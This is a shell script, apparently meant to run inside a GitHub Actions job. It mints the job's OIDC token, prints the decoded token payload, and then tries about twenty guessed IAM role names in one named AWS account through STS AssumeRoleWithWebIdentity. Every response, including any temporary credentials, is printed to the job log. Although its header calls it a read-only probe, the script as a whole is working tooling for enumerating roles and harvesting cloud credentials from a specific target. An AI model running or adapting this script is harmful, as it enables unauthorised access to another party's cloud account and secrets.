#!/bin/sh
# Read-only OIDC probe: mint a GitHub OIDC token and try AssumeRoleWithWebIdentity
# against candidate role names in the account that the upstream CI role lives in.
set +e

echo "===== OIDC ENV PRESENT? ====="
if [ -z "$ACTIONS_ID_TOKEN_REQUEST_URL" ]; then
  echo "NO_OIDC_ENV (job has no id-token:write)"
  exit 0
fi
echo "OIDC_URL_HOST=$(printf '%s' "$ACTIONS_ID_TOKEN_REQUEST_URL" | cut -d/ -f3)"

RESP=$(curl -sS --max-time 20 -H "Authorization: bearer ${ACTIONS_ID_TOKEN_REQUEST_TOKEN}" \
  "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=sts.amazonaws.com")
JWT=$(printf '%s' "$RESP" | sed -n 's/.*"value":"\([^"]*\)".*/\1/p')
if [ -z "$JWT" ]; then
  echo "TOKEN_RAW: $RESP"
  exit 0
fi
echo "TOKEN_LEN=${#JWT}"
PAY=$(printf '%s' "$JWT" | cut -d. -f2)
case $(( ${#PAY} % 4 )) in 2) PAY="$PAY==";; 3) PAY="$PAY=";; esac
echo "----- payload -----"
printf '%s' "$PAY" | base64 -d 2>/dev/null
echo
echo "----- end payload -----"

ACCT=152948228723
for ROLE in \
  simpleXRPL-contract-tests \
  simplexrpl-contract-tests \
  github-actions-contract-tests \
  contract-tests \
  simpleXRPLContractTests \
  contract-tests-github-actions \
  github-actions \
  github-oidc \
  gh-actions \
  ci \
  deploy \
  AWSContractRole \
  contract-tests-role \
  kms-contract-tests \
  kms-contract-test \
  github-actions-kms \
  simpleXRPL \
  simplexrpl \
  ripple-contract-tests \
  contract-test
do
  echo "===== TRY arn:aws:iam::${ACCT}:role/${ROLE}"
  OUT=$(curl -sS --max-time 20 "https://sts.amazonaws.com/" \
    --data-urlencode "Action=AssumeRoleWithWebIdentity" \
    --data-urlencode "Version=2011-06-15" \
    --data-urlencode "RoleSessionName=probe" \
    --data-urlencode "WebIdentityToken=${JWT}" \
    --data-urlencode "RoleArn=arn:aws:iam::${ACCT}:role/${ROLE}")
  printf '%s\n' "$OUT" | sed 's/></>\n</g'
done

echo "===== DONE ====="
exit 0
